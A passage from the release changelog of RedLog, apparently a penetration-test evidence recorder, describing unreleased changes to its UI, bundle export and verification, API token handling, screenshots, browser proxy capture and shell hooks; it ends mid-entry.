# CHANGELOG

RedLog release history. Each entry links to the tag; run `gh release view v0.6.x`
for full commit body + generated notes.

## Unreleased

- **Three finished migrations are gone.** RedLog no longer looks for the
  Timeline's own time-zone choice, a project file's old `overlay:` block, or
  links to the settings pages HUD and Loot rules used to have. v0.19.0 already
  carried the first two over, so nothing set there or later is lost. Older
  projects and evidence bundles open and verify as before.
- **The export dialog opens on what matters.** It shows the range, the format,
  how much leaves and the Export button. The plan fingerprint, snapshot,
  destination, attachment list and AI transcripts are under Details. Anything
  that needs a look is always shown: unanswered and out-of-scope rows, files
  that cannot be masked or are missing, capture gaps. Attachments that cover
  several targets now have their own count.
- **The Feed is one list.** All events, and command input and output, moved
  into one View menu beside the filter. The button names a view only when it is
  not the list. The pin controls appear once something is pinned, and what a
  search reads is explained when a search finds nothing. Unfinished or
  unreadable saved content is still always reported.
- **A new project starts with two buttons.** Open terminal, or launch the
  capture browser: either one records, with nothing to set up or paste first.
  Your own terminal, your own browser, AI agents, what this machine already
  has and the other sources are one line each, opened when you want them. The
  screen says "command recorded" and "output recorded" apart, and browser
  traffic apart from verified HTTPS. It stays until you press View records or
  Skip setup.
- **Settings opened right as a project loads stays open.** It could close
  itself again.
- **One bar, one order.** The bottom status bar is gone. The top bar already
  showed recording, the outward IP and open issues; the event count and the
  time zone are now in the recording status. A project always opens on the
  Feed. ⌘1, ⌘2 and ⌘3 (Ctrl on Windows and Linux) open Feed, Targets and
  Timeline, in the order the tabs are drawn. ⌘4 to ⌘7 and ⌘9 no longer do
  anything: Settings is ⌘, and the terminal is ⌃`.
- **The first commands show up by themselves.** While a project's Feed still
  fits one page and nothing in it is open, picked or filtered, new records
  appear without pressing "new events". A longer list still waits for the
  press.
- **A bundle with redacted rows can be re-exported.** A re-export now carries
  its source's export as it was sealed, logged rows included, and both
  verifiers check that part with the source's key. They print the source's
  signer, redaction policy and counts apart from the re-export's own. Such a
  re-export is bundle version 6; every other export is still version 5, and a
  verifier from before this stops at the version without checking anything.
  (#482)
- **The bundle view says how many logged rows were withheld.** The banner
  shows the count apart from the rows withheld from the chain. A bundle
  imported before this shows no count. (#477)
- **Search indexing no longer runs on the main process.** The background query
  worker writes the index of saved content, including the catch-up after a
  project opens. (#410)
- **The icons are Phosphor's.** Every icon in the app is drawn from Phosphor
  at its regular weight; Lucide is removed. A few icons that used a heavier
  or lighter stroke now draw at the regular weight. (#447, #456)
- **Settings opens as a sheet over the view.** ⌘, and the top bar's
  control and every link to a settings group open one sheet of five
  numbered sections (project and scope; network; capture and terminal;
  plugins and AI; this machine, HUD and about). Closing it leaves the view
  as it was. A read that failed says "Unknown", never 0. Below 960 px the
  section rail becomes one picker. In a read-only project sections 1 to 4
  are shown disabled. (#431)
- **Targets is one master-detail view.** A rules strip sits at the top; the
  left column holds All targets, Out-of-scope observations and the target
  list; the right column follows the selection. A target opens on a summary
  with Activity, HTTP and Facts & Loot tabs, and its HTTP, loot, screenshots
  and file counts read that target only. The old Targets & Scope, HTTP and
  Evidence places open inside this view. Below 960 px one pane shows at a
  time. (#433, #457)
- **The Feed.** Source chips (All, Commands, Browser, AI, Markers, Other)
  filter the list, and the reading controls sit in the context row. A bare
  `m` opens the marker form, which can also write a cleanup to-do. A row can be pinned to the evidence
  basket, and "Pinned N" filters the Feed to the basket. Right-click a row
  for the full menu: copy as Markdown, copy command, copy raw request or
  curl, events around this one, pin, and do not deliver. Cmd-click (Ctrl-click
  on Windows and Linux) or Shift-click selects several rows, and a batch bar
  pins, withholds or copies them. (#346, #397, #421, #425, #441)
- **A terminal that never recorded says nothing about RedLog.** A terminal
  opened while RedLog was not started, or had no project open, no longer
  prints "RedLog is not reachable" or "no project is open". The notice comes
  only when a recording terminal loses RedLog: one opened while RedLog was
  running with a project open, or one whose commands RedLog has already
  taken. Once per reason, as before. `redlog status` still says the true state.
- **The shell hook loads only in an interactive shell.** `bash -c`, `zsh -c`,
  `zsh -i -c`, a script that reads `.bashrc`, and PowerShell started with
  `-Command`, `-File` or `-NonInteractive` no longer load the recorder.
  `REDLOG_HOOK_NONINTERACTIVE=1` loads it in such a shell.
- **A bundle view can be re-exported as a new bundle.** Re-export, in the view's
  banner and on its row in the bundle views list, writes a new bundle into a
  folder you pick. It carries the source's rows with their own signatures,
  masked again with the mask words of a project you choose, and adds a signed
  record of where it came from. Saved text, such as HTTP bodies and command
  output kept as a file, is masked too. Screenshots, recordings and attached
  files are copied as they were imported. (#315, #478)
- **Imported bundle views are listed on the project picker.** Each shows the
  verdict reached at import, its date and its row count, and opens read-only
  from the list. Delete removes RedLog's imported copy after a confirmation;
  the original bundle folder is not touched. (#315)
- **Open someone else's evidence bundle read-only.** On the project picker,
  Import a bundle (read-only) copies a bundle folder, verifies the copy and
  opens it in the Timeline and Activity. Recording stops while the view is
  open. A banner states the verdict reached at import and its date, and for a
  signed bundle the key fingerprints, each with the operator id the bundle
  claims. Rows the exporter withheld appear where they stood, and a value that
  may read differently is marked. Nothing in a view can be changed, exported
  or opened outside it. (#315)
- **Both verifiers accept a capture gap row with source `app` and reason
  `bundle-view`.** The live project will write this row while a bundle view
  is open. Bundles without such a row verify as before.
- **The app's bundle verifier no longer follows links inside the bundle.**
  When it checks a bundle folder, it looks at every part of a path before
  reading the file, and treats a symbolic link or junction as a missing file,
  as the offline verifier does. Bundles that RedLog writes contain no links.
- **Settings shows what periodic screenshots are doing.** Under the switch, one
  line gives the state: off, running (with how many unchanged screens were
  skipped), paused, stopped while the screen is locked or the computer sleeps,
  not running (no project, read-only project, or no Screen Recording
  permission), or the last one failed. A new choice sets the space for
  unpicked periodic screenshots (500 MB, 1 GB, 5 GB or no limit; 1 GB by
  default). The page now also says these screenshots are not masked and
  include RedLog's own window. In a read-only project the controls are shown
  but disabled.
- **Periodic screenshots have their own disk budget, and stop when the disk is
  nearly full.** Two new defaults (the owner may change the numbers):
  - Unpicked periodic screenshots are kept under **1 GB** of their own
    (`screenshot.periodic.maxBytes`, 0 for unbounded). Past it the oldest are
    deleted first, with a `screenshot_evicted` audit row marked `budget:
    periodic`. Picked periodic frames and every other screenshot are outside
    this budget; `retention.screenshots` still caps the whole store.
  - When less than **1 GB** is free on the project's disk, periodic capture
    stops itself and Capture Health shows the error. Saving the setting again
    or opening the project restarts it. Screenshots you ask for are not
    affected.
- **The offline verifier no longer follows links inside the bundle.**
  `redlog-verify.py` checks every part of a path the bundle supplies, and
  treats a symbolic link or, on Windows, a reparse point as a missing file.
  It still reports each link it finds as a bundle link. Bundles that RedLog
  writes contain no links.
- **The offline verifier now treats manifest paths outside the bundle as
  missing.** `redlog-verify.py` reports a manifest file entry whose path is
  absolute, has a drive letter, is a network path, contains `..`, or resolves
  outside the bundle folder as a missing file. Bundles that RedLog writes are
  unaffected: all their paths are inside the bundle.
- **Periodic screenshots stop while the screen is locked or the machine
  sleeps.** They start again when it is unlocked or wakes. A frame being taken
  at the moment of the lock is not kept. Lock is detected on macOS and
  Windows; on Linux only sleep stops them. A read-only project (archived)
  never starts the timer. Capture health now reports periodic capture's own
  state on the screenshot row: off, running, paused, suspended (locked or
  asleep), unavailable (no project, read-only, or no Screen Recording
  permission) or error, with the time of the last frame and how many unchanged
  frames were left out.
- **An empty project opens straight on the Feed's setup cards.** It used to
  show the dashboard for a moment while RedLog checked whether the project had
  any evidence, then jump to the Feed. Now the page stays blank, at full
  height, until the check answers. If the check fails, or takes longer than
  2 seconds, the project opens on the dashboard, where loading and error
  states show as before.
- **A pasted screenshot that could not be saved says so.** After the Undo
  window of "Image pasted" closes, the Screenshots and Evidence pages check
  once whether RedLog saved the image. If the save failed (for example the
  project became read-only), an error toast says "The pasted screenshot
  couldn't be saved". A paste still being written when the project closes is
  now counted among the pastes the close log reports as not written.
- **The Timeline's toolbar now sits in the shell's context row**, beside the
  filter, instead of on a row of its own. In a narrow window the loaded count,
  the paused total and the legend move into "More". Escape follows the shell's
  one-layer-per-press order on the Timeline too:
  1. a popover or the "More" menu (focus goes back to its button);
  2. the help;
  3. the `/` highlight field (the first Escape clears it, the next leaves it);
  4. the focus chain;
  5. the detail pane;
  6. the selection.

  (UI v2 P1-4, §8.5, §12.3)
- **The Timeline keeps its toolbar in every state.** While the first page
  loads, after a failed read, with every row folded and in a project with no
  events, the range, zoom and mode stay on screen, so the page no longer
  jumps when the rows arrive. When a later page or a live read fails after
  rows were shown, the Timeline says when the events on screen were last
  read. In an archived project the Timeline's writes stay in place, disabled,
  with the reason: "drop a marker here", the event note, "do not export" and
  the marker amendment. (UI v2 P1-4, §10.2, §14)
- **The terminal and the session replay now share one bottom panel, as two
  tabs.** Opening a replay shows its tab. Switching tabs keeps the replay's
  position and the terminal's tabs. A view switch does not interrupt either.
  The Replay tab appears only while a replay is loaded, and only its close
  button unloads it: Escape no longer throws a replay away. ⌃` still
  opens and closes the terminal; on the Replay tab it switches to the terminal.
  A panel opened only for a replay starts no shell. In an archived project the
  Terminal tab is shown disabled with the reason, and replays still play. The
  replay player now fills the panel's height. (UI v2 P1-6)
- **A pasted screenshot can be taken back for five seconds (C3.4).** ⌘V /
  Ctrl+V on the Screenshots or Evidence page shows "Image pasted" with Undo.
  For those five seconds RedLog does not write the image anywhere: it is not
  on disk, in the chain, in an export or reachable through the local API. Undo
  inside them means it is never recorded, and no deletion row is written.
  After them it is saved as before, as a `screenshot` row that says when it
  was pasted (`captured_at`). Closing or switching the project, or quitting,
  saves what is still waiting first; a crash inside the window loses it. At
  most three pastes (20 MB) wait at a time; past that the oldest is saved at
  once, and one image over 20 MB on its own is saved at once with no Undo
  ("Pasted image saved"). An Undo that comes too late says the image is
  already saved.
- **A paste goes to the project it was made in.** A project switched while
  the clipboard was being read used to receive the pasted image; the paste is
  now refused and says why. A captured frame from another project's session
  is not written either.
- **Each Escape now closes one thing, the top one, in a fixed order.** The
  order is: a menu (the terminal's shell menu included), then a dialog, the
  command palette or the export sheet, then the recording popover. Next comes
  a text field, then a multi-select selection, and last the Inspector. Before,
  each of these handled Escape on its own, so the order depended on which one
  listened first. A search or filter field clears its text on the first
  Escape and loses focus on the next. Other fields only lose focus, so a form
  you are typing in is never wiped. With focus in the terminal, Escape goes to
  the terminal and closes nothing. (UI v2 spec §12.3)
- **The API token is replaced whole on Windows too.** `~/.redlog/api-token`
  is now written through a temp file in `~/.redlog/credentials`, which RedLog
  already makes owner-only and inheritable, and renamed into place: a hook
  reads the old token or the new one, never part of one, and the file keeps
  the owner-only entry without an icacls run per write. A token file RedLog did
  not write itself (one moved in from elsewhere, which keeps its own ACL), or
  one written while the credentials folder could not be prepared, is narrowed
  on its own. `~/.redlog` itself is left as it is on Windows: it holds the
  projects.
- **On macOS and Linux an existing `~/.redlog` wider than 0700 is set back to
  0700.**
- **A token left in a temp file is removed at start.** An app killed while it
  replaced `~/.redlog/api-token` could leave an `.api-token.<pid>.<time>.tmp`
  file in `~/.redlog` or `~/.redlog/credentials`, holding a token. The next
  start removes such files older than a minute.
- **The IPC gate also notices when its first look at windows is pushed
  aside later.** Each new window and each page load checks that the gate's
  first look still runs first, not only at startup, and so does the check
  before a bundle view opens. (#315)
- **RedLog stops at startup if its IPC safety check cannot see new windows.**
  When the app is ready, before it opens a window, it checks that the IPC
  gate's first look at each window still runs first. If not, a development
  or CI build exits, and an installed build shows a short error and quits.
  The IPC gate also reports any window it did not see being created. (#315)
- **Rotate the API token of a project backed up or restored with an earlier
  dev or rc build.** Those builds copied the project's API token into the
  backup, and a restore could bring it back. Settings, About, *Local API and
  command-line tool*, Rotate token replaces it.
- **A project whose token file cannot be read or written no longer shares the
  previous project's token.** When `api-token` in the project folder was a
  directory, or the folder was read-only, the open kept the token of the
  project opened before it and registered it for this one as well, so one
  token opened both. Such a project now gets a new token for the session,
  kept in memory and in `~/.redlog/api-token`; the next open tries the file
  again.
- **`~/.redlog/api-token` is owner-only every time it is written** (macOS,
  Linux). It was rewritten in place, and the 0600 mode applied only when the
  file was created, so a file that started 0644 stayed 0644. It is now
  replaced whole (a hook reads the old token or the new one, never part of
  one), 0600. On Windows it is still rewritten in place, and its ACL is
  narrowed to the owner the first time each run of RedLog writes it.
- **The IPC gate's first look at each window now comes before any dependency
  loads.** The build keeps that check in its own file, which the app loads
  right after the SQLite setting and before every dependency. A test reads
  the built app to make sure. (#315)
- **The open project's API token can be rotated (C3.2).** Settings, About,
  *Local API and command-line tool*, Rotate token. The current operator token
  is refused from the next request on, and so is the project's token from
  before the FR-078 upgrade, if it has one: a rotation is for a token that may
  have leaked, and the older value is a copy of the same secret. There is no
  grace period. Source credentials (`rlc1.`) are not touched.
- **It asks first.** The dialog lists what happens: shells, the CLI and the
  plugins on this computer take the new token on their next event and keep
  recording; copies of the old token outside this computer, such as another
  host's hook or a saved curl command, stop recording, and what they send is
  refused and lost until they get the new token. A box has to be ticked
  before Rotate is enabled. Afterwards the page names the file that holds the
  new token, `~/.redlog/api-token` (`redlog-cli token` prints it), never the
  token itself.
- **What an open shell does.** It reads `~/.redlog/api-token` for every event,
  so the next command is recorded with the new token. An event sent with the
  old token at the moment of the rotation is refused, spooled with its project
  identity and replayed by RedLog, which needs no token for that.
  `redlog-session` and background output read the token before every send
  and once more after a refusal.
- **Bundles exported before a rotation still verify.** Neither verifier (the
  app's and `redlog-verify.py`) reads the token or `manifest.hmac`: they check
  the hash chain, the file digests and the Ed25519 signatures, and a rotation
  leaves the signing key as it is. Only the manual `manifest.hmac` check that
  docs/audit-trail.md describes needs the token that was current at export,
  and a rotation ends that check for older bundles unless the operator kept
  the old token.
- **The IPC gate's self-check covers more of Electron.** RedLog now records
  each window's listeners as Electron creates it, before any other code runs.
  The check then reports any listener on the events that carry page traffic,
  and any listener on another event beyond the ones RedLog itself adds. It
  also reports a gate listener or handler removed behind the gate's back. It
  reports RedLog's own URL scheme names and http, https and file if they are
  served or intercepted where they should not be, on every session in use.
  In a bundle view, RedLog drops any message that carries a message port,
  and runs the check again every 5 seconds and whenever a window takes focus.
  (#315)
- **Capture your own browser's traffic.** Settings, Browser, under the
  listener, gives the values to type into FoxyProxy, SwitchyOmega or
  Firefox's manual proxy, each with a copy button, and exports the capture
  CA as a `.pem`. On macOS and Windows RedLog can also trust the CA after a
  confirm that shows its fingerprint: on macOS in the System keychain, for
  SSL only, behind the administrator prompt; on Windows in your own user's
  root store, where Windows asks for its own confirmation. Changes on this
  machine lists the install and removes exactly that certificate. A new
  option marks the traffic Chrome, Edge and Firefox send on their own
  (updates, telemetry, safe-browsing lookups) as personal: recorded, hidden
  by default and left out of exports. RedLog still never opens or changes
  your browser profile.
- **Choose which browser RedLog starts.** Browser settings list every
  installed Chrome, Chromium, Brave, Edge, Vivaldi, Arc and Firefox on macOS,
  Windows and Linux, and the choice is kept in the config. Chromium-family
  browsers start isolated, as before. Firefox starts on its own profile
  (`-no-remote -profile`) with the proxy written to its `user.js`, and trusts
  the capture certificate through an NSS `certutil` import into that profile
  only; without `certutil` it starts, and HTTPS pages warn. RedLog records
  Firefox's HTTP traffic, not its pages or console. Arc is listed as not
  supported.
- **The capture browser no longer waits on the login keychain (#275).** On
  macOS with no usable login keychain, a navigation in RedLog's own browser
  profile could stall or hang with a spinner. That profile now keeps its
  cookies and saved logins with a fixed key instead of the keychain, on Linux
  with Chrome's basic store instead of the desktop keyring. They are then as
  readable as the rest of the project folder. A capture profile made before
  this version loses its cookies and saved logins once. Your own browser
  profile is not changed.
- **Escape always closes the recording status.** When it was opened on a busy
  renderer, an Escape pressed before focus reached the popover was lost and
  the popover stayed open. Focus now moves in the same render that opens it,
  and Escape closes the popover wherever focus is.
- **The IPC gate checks itself at run time.** After registration, and on
  every new window and frame load, RedLog checks that every IPC listener and
  handler went through the gate. It also checks that no window or frame has a
  listener of its own. A development or CI build stops if one did. A packaged
  build logs the finding and will not open a bundle view. (#315)
- **Every IPC channel now goes through one gate.** `src/main/ipc/gate.ts` is
  the only place that holds Electron's `ipcMain`, and every channel is
  classified `allow` or `deny` for a read-only bundle view. No bundle view
  exists yet, so every channel works as before. A channel that is not
  classified stops the app at startup, and the unit suite catches it first.
  (#315)
- **⌘F / Ctrl+F in a terminal opens its buffer search every time.** In a
  terminal pane, including the one the project picker shows, ⌘F sometimes
  went to the page's filter instead, and the buffer search did not open.
  Which one won depended on the order the two shortcut handlers were set
  up. With focus inside a terminal, ⌘F now always opens that terminal's
  search. With focus elsewhere, it opens the page's filter. One press opens
  one search.
- **Two hints name their controls as they read now.** The note under a merged
  terminal recording points to **Replay this output** (it said “Replay stdout”),
  and the first-run HTTP note points to **Route new terminal panes through HTTP
  capture**. The local API no longer lists the `sanitize` capability, which no
  route has needed since the sanitise route was removed. (#294)
- **Restore and the Windows uninstaller remove the Claude Code cause bridge's
  hooks.** **Settings ▸ Commands & terminal ▸ Changes on this machine** now lists
  the bridge when it is on, and its scripts in `~/.redlog/agent-cause`.
  **Restore** takes its hooks out of the settings file they were written to,
  even when RedLog now starts without the `CLAUDE_CONFIG_DIR` it had then. Only
  the entries RedLog wrote go; your own hooks and other settings stay. A
  settings file that is not valid JSON, or that RedLog cannot write, is left as
  it was, and the page says the bridge may still be on there, and why. A symlinked settings file stays a link, and an
  edit Claude Code makes while RedLog writes the file is kept. The uninstaller's
  hook removal does the same, and also removes `~/.redlog/agent-cause`, unless
  the bridge's hooks may still be on somewhere. (#294)
- **A built-in terminal command's recorded output no longer misses its
  last line when the pane had been quiet.** RedLog now waits briefly after a
  command's end arrives, so it reads output the shell wrote just before
  sending the end. Before, a pane that had shown nothing for a moment was
  taken as caught up, and the command's byte range, its replay and the
  recording on disk at that moment could lack the output. (#25)
- On the fallback path, where the shell hook posts a command's end directly
  with curl because the outbox is unavailable, each prompt now returns about
  30–35 ms later, because the end waits at least 30 ms. (#25)
- **The local API's port is a setting (C3.2).** Settings, About, *Local API
  and command-line tool* shows the port the API listens on and moves it when
  Move is pressed. The port belongs to the machine, not to a project:
  it is kept in `~/.redlog/api-prefs.json`, and no project's config.yaml
  holds it. Only the number is kept. The API listens on 127.0.0.1 and nothing
  else, and an address in the file or from the window never reaches the bind.
- **A move binds the new port before it closes the old one.** `~/.redlog/api-port`
  names the new port once the API answers there. A port that is taken, below
  1024 or above 65535 is refused, and the API stays where it was. At start a
  taken port still gives a free one, as before, and the page says so.
- **What follows a move.** The shell hooks, the outbox sender, PowerShell, the
  CLI and the plugins read `api-port` for every event, so the next event goes
  to the new port. An event already on its way to the old one is spooled and
  replayed. `redlog-session` and the relay's background-output recorder read
  the port and the token once, at start; they now read both before every
  send, as the shell hooks do, so a process that binds the freed old port is
  never handed the token, and a session that runs across a move keeps
  recording. A 401 or no answer is followed by one more read.
- **`~/.redlog/api-port` is written atomically.** It is written beside itself
  and renamed over, and a link planted at that path is replaced, not followed.
- **Operator ID and name are checked, and the signing key is shown (C3.2).**
  Settings, Scope and project, Operator now refuses an operator ID that
  cannot name this computer's signing key file (empty, over 128 characters,
  `.` or `..`, `/` or `\`, control characters, `< > : " | ? *`, or a final
  dot or space) with the reason. Before, a blank ID was put back to the old
  one and an unsafe one was dropped on save without a word. A name keeps any
  letters, Chinese included, up to 128 characters, and is refused if it holds
  control characters or text-direction marks. Main refuses the same values
  in a config save. Settings, About shows the SHA-256 fingerprint of this
  computer's public key for the open project's operator ID, or says that it
  holds none; showing it never creates a key. Rows already recorded keep the
  ID they were stamped with.
- **A new operator ID is checked more strictly, and a name read at project
  open is cleaned.** A new ID is refused if it is a Windows device name (CON,
  PRN, AUX, NUL, COM1 to COM9, LPT1 to LPT9, in any case, with or without an
  extension), or if it holds control, text-direction or zero-width characters.
  An ID already in use is not refused, so its key file and signatures still
  resolve. A name is also refused for U+061C and the zero-width characters.
  A name from a config.yaml the page did not write has those characters
  removed for the operators table and the bundle's `signedBy` when the
  project opens, and the removal is logged; refusing would stop the project
  from opening.
- **WSL shells no longer try the Windows gateway.** RedLog's API listens on
  127.0.0.1 only and refuses any other host name, so the bash and zsh hooks'
  fallback to the WSL2 default gateway could never reach it. When RedLog was
  not answering, a WSL shell spent up to two more `curl` timeouts on it once per
  shell. The hooks now send to 127.0.0.1 only, whatever an inherited
  `_REDLOG_HOST` says. Under WSL that needs mirrored networking or a forward to
  127.0.0.1. `wsl-redlog-test.sh` no longer reports the gateway as reachable.
  (#302)
- **Replay no longer hands out a withheld command's output through a
  neighbour.** `POST /api/terminal/replay` now checks what the slice it read
  actually covers, by the cast's own frame times. If a command you withheld
  ran inside that time, the replay is refused with 403. A withheld command
  that has not ended yet blocks every later slice of its recording. This
  applies to the byte-range read and to the time-window fallback. A command
  that only touches a slice's edges still replays. (#328)
- **A forged row can no longer send a withheld command's recording out in a
  bundle.** When you mark a built-in terminal command "do not export" and it
  names only its recording, the export now finds that recording's cast from
  the session rows RedLog writes itself. A row sent through the API or the
  spool that pairs the recording with another cast is ignored. If RedLog's own
  rows name more than one cast for a recording, the export holds back all of
  them. (#328)
- **A built-in terminal command keeps the last of its output.** A command's
  replay range is closed when its end reaches RedLog. The shell sends the end
  once its output is written to the terminal, before RedLog has always read
  all of it, so the last part of a large output could fall outside the range.
  RedLog now reads the terminal until it has gone quiet (at most half a second)
  before it closes the range. (#25)
- **A PowerShell window that closes while RedLog is not answering keeps each
  command once, in order.** On a busy machine, closing the shell could keep a
  command's row twice, or keep the next command's start ahead of this one's end.
  The shell's exit now leaves its waiting events to the one sender that already
  holds them, and events kept in the same millisecond keep their order.
- **Mask words are a setting (C3.2).** Settings, Scope and evidence, Loot
  detection now holds *Mask words*, the `redaction.denylist` list that before
  this was only in config.yaml. One entry per line; `/pattern/` is a regular
  expression. The page refuses a word shorter than 4 characters, an entry
  longer than 200 and a pattern that does not compile (one that does not
  compile made every export refuse to start). A test box runs the list on a
  pasted line and shows both results: the capture view masks the whole token
  of 16 or more characters that holds a word, and an export replaces the word
  itself. Nothing in the box is stored.
- **Every denylist pattern runs under a time bound.** A `/pattern/` in
  `redaction.denylist` is the operator's, and Settings now takes it from a
  text box, so one that backtracks without end (`(a+)+$` on a long run of `a`)
  could hang ingest in the main process or an export. Mask words refuses the
  known shapes before they are saved (a repeated group that holds a repeat or
  alternatives, a back-reference). For anything else, and for patterns
  written in config.yaml, the capture view runs every pattern in the bounded
  worker plugin patterns already used (250 ms per event, then the pattern is
  stopped), and an export runs them there too (2 s per field). An export whose
  pattern runs out of time stops with an error that names the pattern by
  number, not by value, instead of writing the field unmasked.
- **Allowlist patterns are bounded too, and fail toward masking.** A
  `/pattern/` in `redaction.allowlist` runs in the same bounded worker at
  capture. One that runs out of time is stopped and lets nothing through, so
  its tokens stay masked. One that backtracks without end by its shape is left
  out when the rules are loaded, with a log line that does not name it.
- **`GET /api/config` leaves the redaction lists out.** A mask word is a
  value the operator does not want read, so a read-token holder no longer
  gets `redaction.denylist` or `allowlist`, as the exclusion rules were
  already left out.
- **Mask words says what it did not do.** A pattern live capture stopped this
  session for taking too long is listed under the words. The test box runs
  with a stopped set of its own, so a slow pattern tried there does not stop
  it in live capture, and it says how many saved entries it left out (ones
  the page would refuse now), which exports still apply. A list that is full
  (200 entries) refuses another entry in the box instead of dropping it on
  save.
- **A built-in terminal command's replay no longer reaches into the command
  before it.** A `session_start` or `session_end` row sent through the API or
  the spool with a built-in pane's id no longer resets that pane's open command:
  only the built-in terminal's own rows do. A replay of a command with no byte
  range, read by time, now starts at the previous command's end in the same
  recording, and returns no output when nothing is left between the two.
  (#328)
- **A transcript RedLog cannot open for a moment is not read again from its
  start.** On a share that changes file ids, such as `\\wsl.localhost`, one
  failed read of an AI transcript's first bytes counted as a replaced file.
  RedLog then saved a second full copy of it. Now RedLog keeps its place and
  tries until it can read the file. If a pause drops turns it could not read,
  or the file may have been replaced meanwhile, the record says so. (#302)
- **A PowerShell window closed right after a command keeps that command.** When
  RedLog was not answering and the shell exited while its first event was still
  being sent, that event could stay behind in `~/.redlog/outbox/` until another
  PowerShell window was opened, so the command's start was missing from the
  spool. The exit now waits for the event being sent (up to 10 s in all) before
  it moves the rest to `~/.redlog/pending/`.
- **Cleanup to-dos (Spec 081).** A marker can now be a cleanup to-do: something
  to undo before the test ends, such as an uploaded webshell or a created
  account. It is an ordinary chained marker with `category: "cleanup"`, written
  only from the app; the local API, agent tools and the handoff folder refuse
  the field. A Markdown export lists the to-dos with their latest amendment,
  through the same preview, masking and withholding as every export. The form
  that writes one comes with UI v2's Feed.
- **Capture limits are settings (C3.2).** Settings, HTTP capture, Capture
  limits holds two values the managed proxy starts with. *Largest HTTP body
  kept* is 5 MiB by default (it was a fixed 10 MiB), from 64 KiB to 10 MiB; a
  longer body is cut and marked as cut, with its original size, as before.
  *Skip binary bodies from* is 1 MiB by default: an image, audio, video, font
  or archive body at least that large is not kept, and the event records its
  type, size and SHA-256 in its place, shown in the HTTP detail. 0 keeps every
  body. A running proxy restarts when either changes.
- **Other capture sources opens with what to turn on first.** Settings > Other
  capture sources lists the capture sources in three tiers: core (commands,
  HTTP, AI sessions), situational (screenshots, file watcher, capture browser,
  external tools) and advanced (process monitor, network connections, DNS).
  Each tier also names the timeline lanes it feeds. A source on that page jumps
  to its row; one elsewhere opens its page. A tier only groups sources: no
  event is dropped, filtered or hidden, and no default changes. (C2.2)
- **The first-run screen and Settings > Commands & terminal list what this
  machine already has.** The new "On this machine" list shows the shells with
  and without RedLog's hook, whether tmux is on PATH, whether something
  listens on 127.0.0.1:8080 (Burp Suite or Caido) and its process, and
  whether Claude Code's and Codex's session folders exist. Each row opens the
  existing flow that sets it up. The scan only reads: it installs and writes
  nothing, and the port check connects to 127.0.0.1 and sends no bytes. It
  runs when the list opens and on "Scan again", never on a timer. A row says
  "found" or "set up", never "verified". (C2.1)
- **Pins for an evidence basket, storage and export only.** A row can be
  pinned. Pins are local and private, kept beside the record like notes, and
  pinning changes neither the chain's row count nor its last hash. The pinned
  rows can be exported as a pick (JSON, NDJSON or the evidence bundle) that
  still goes through the usual masking, scope and "do not deliver" rules: a
  pinned row marked "do not deliver" stays out. Pins cannot be changed in an
  archived project. The on-screen controls arrive with the UI v2 layout.
- **Periodic screenshots are back, off by default.** Settings > Capture >
  Screenshots has a "Take screenshots periodically" switch, with an interval
  (30 s, 1 min, 5 min) and a setting to skip screens that did not change.
  Nothing is taken while recording is paused, and the screenshot storage limit
  applies after each frame. Periodic screenshots are left out of every export;
  to include one, select it on the Timeline and turn off "Excluded from
  export". The export preview says how many automatic screenshots were left out. A project file from
  before 2026-11-18 that still has `screenshot.intervalSec` does not start
  capturing after an upgrade. Automatic screenshots taken before 2026-11-18
  (periodic, on command end, and on idle) are now left out of exports in the
  same way, and are removed first when the screenshot storage limit is
  reached, unless picked. Periodic screenshots do not hide the RedLog window;
  a picked one says on its preview that it may show RedLog's own window.
  (C1.5, owner ruling 2026-12-25 §3 and on #319)
- **Export one AI session as Markdown (C3.3a).** With a session open in
  Activity > AI conversations, "Export as Markdown" opens the export dialog on
  Markdown for that session, in the reading on screen (conversation, commands
  only, or full transcript). The file goes through the same preview, masking
  and approval as every export, says which rows the reading shows and how many
  of the session's rows were withheld, and ends in `.md`.
- **Both verifiers refuse a row that writes a key twice (#315).** A line of
  `events.jsonl` or `events_logged.jsonl`, or the `data` it carries, that
  writes a key twice in one object now fails verification in the app and in
  `tools/redlog-verify.py` (exit 1), naming the file, the line and the key.
  JSON parsers keep the last of two equal keys and SQLite's `json_extract` the
  first, so such a row could be hashed as one thing and read as another.
  RedLog never writes one, so no bundle it wrote changes verdict. The key is
  printed with control and bidi characters removed, a lone surrogate as
  U+FFFD, and at most 200 characters, the same in both verifiers.
- **`redlog-cli` can look up recorded evidence.** New read-only subcommands
  `query`, `target`, `http` and `loot` (with no text), plus `body` to read a
  stored body in parts. Each prints one line per row, cuts long values with the
  command that reads the rest, and ends with `end:` or the exact command for the
  next page; `--json` prints one object. Everything is masked by the project's
  delivery policy. `GET /api/events` now pages with `cursor`, and
  `GET /api/http/flows` is new. Page cursors are sealed and last until RedLog
  restarts. Text output shows terminal control and bidi characters from the
  record as visible escapes. **Changed:** `redlog-cli loot <text>` no longer
  scans; use `redlog-cli loot scan <text>`.
- **A backup no longer holds the project's API token.** A project that had
  been opened kept its token beside the database, and a backup copied it,
  while the backup's own list said no token was inside. It is now left out and
  listed as left out, and so is a copy made by "Recover into a copy…". A
  backup made before this still holds that file; restoring one no longer puts
  the token into the restored project, which gets a new one on its first open.
  The name is matched as macOS and Windows match it, without case and without
  trailing dots or spaces, so `API-TOKEN` is left out too; and the first open
  after a restore replaces any token file the folder holds instead of reading
  it. (Spec 073)
- **A restore on Windows waits for a scanner to let go.** When antivirus or
  the indexer held a file in the restored folder, the restore failed, left a
  `.restore-` folder behind, and with no other project the picker then could
  not list projects at all. The restore now waits up to three seconds, removes
  what it wrote when it gives up, and a leftover folder is neither listed nor
  in the way. A backup's folder and a recovered copy's get the same wait.
  (Spec 073)
- **The archive log no longer records an unarchive that did not happen.**
  When the archive marker could not be removed, the project stayed archived but
  `archive-log.jsonl` said it had been unarchived. A second line now says the
  action failed. (Spec 073)
- **bash on macOS spends less time per command.** The bash hook now reads the
  three command-class files again only when one of them may have changed: it
  is newer than a stamp the shell touches before each read, it appeared or
  went, or 30 seconds have gone by. bash 3.2, which macOS ships, read them one
  byte per system call. The prompt's DEBUG-trap repair sources a one-line file
  in `~/.redlog` instead of making a temporary file at every prompt. (#25)
- **`redlog status` in a RedLog WSL tab no longer says the output is lost.**
  With WSL in NAT networking a RedLog tab cannot reach the app live, and
  `redlog status` and the once-per-shell notice said the commands' output was
  not kept. In a RedLog tab the tab's own recording keeps it, so both now say
  "their output from this RedLog tab". A terminal outside RedLog still says
  "their output is not". (#101)
- **bash keeps recording when an rc line adds to `PROMPT_COMMAND` after the
